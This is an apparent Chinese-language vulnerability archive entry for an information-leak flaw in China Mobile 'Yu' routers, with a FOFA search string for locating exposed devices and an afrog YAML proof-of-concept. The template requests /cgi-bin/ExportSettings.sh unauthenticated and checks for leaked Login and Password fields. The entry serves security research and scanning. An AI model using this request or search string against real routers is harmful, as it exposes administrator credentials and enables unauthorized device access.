---
title: 'china-mobile-export-settings-info-leak: 中移禹路由器 信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 中移禹路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/china-mobile-export-settings-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/YsPFfOJmU68gHnmCYn5bmvUJg2o8bNyuLKWBM3kVsaOaO1I1gANb4HePvKvzrRkEy2fA5t46crz2SiQXpMeSDqPqAwokWE-B5rOQPoGwIVhpXJDNS-b5cHe3Cd7lwzFJxYgtNpFLl2Q
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E8%B7%AF%E7%94%B1%E5%99%A8/%E4%B8%AD%E7%A7%BB%E9%93%81%E9%80%9A%E7%A6%B9%E8%B7%AF%E7%94%B1%E5%99%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/apple_52661176/article/details/132352147
- https://www.cnblogs.com/hmesed/p/16269724.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8-%E7%A6%B9%E8%B7%AF%E7%94%B1-ExportSettings.sh-%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2020-67110.md
- https://github.com/SleepingBag945/dddd/releases
- https://avd.aliyun.com/detail?id=AVD-2021-898599
- https://blog.csdn.net/qq_47289634/article/details/138658799
- https://zone.ci/aliyun/ali_nonvd/252070.html
---

# china-mobile-export-settings-info-leak: 中移禹路由器 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YsPFfOJmU68gHnmCYn5bmvUJg2o8bNyuLKWBM3kVsaOaO1I1gANb4HePvKvzrRkEy2fA5t46crz2SiQXpMeSDqPqAwokWE-B5rOQPoGwIVhpXJDNS-b5cHe3Cd7lwzFJxYgtNpFLl2Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：中移禹路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

中移禹路由器ExportSettings处存在信息泄露漏洞，攻击者可以获取后台权限。fofa: title="互联世界 物联未来-登录"

## PoC

```yaml
id: china-mobile-export-settings-info-leak

info:
  name: 中移禹路由器 信息泄露漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    中移禹路由器ExportSettings处存在信息泄露漏洞，攻击者可以获取后台权限。
    fofa: title="互联世界 物联未来-登录"
  reference:
    - https://mp.weixin.qq.com/s/HgwGxIiIj4XrvNS_AvoruA
  created: 2023/05/26

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/ExportSettings.sh
    expression: |
      response.status == 200 && 
      response.body.bcontains(b"'Login'=") &&
      response.body.bcontains(b"'Password'=") &&
      response.body.bcontains(b"'HostName'=") &&
      response.body.bcontains(b"'WebInit'=")
expression: r0()
```

独立文件：[`pocs/2025/2025_china-mobile-export-settings-info-leak-中移禹路由器-信息泄露漏洞.yaml`](../../pocs/2025/2025_china-mobile-export-settings-info-leak-中移禹路由器-信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/china-mobile-export-settings-info-leak.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E8%B7%AF%E7%94%B1%E5%99%A8/%E4%B8%AD%E7%A7%BB%E9%93%81%E9%80%9A%E7%A6%B9%E8%B7%AF%E7%94%B1%E5%99%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/apple_52661176/article/details/132352147
- https://www.cnblogs.com/hmesed/p/16269724.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8-%E7%A6%B9%E8%B7%AF%E7%94%B1-ExportSettings.sh-%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2020-67110.md
- https://github.com/SleepingBag945/dddd/releases
- https://avd.aliyun.com/detail?id=AVD-2021-898599
- https://blog.csdn.net/qq_47289634/article/details/138658799
- https://zone.ci/aliyun/ali_nonvd/252070.html
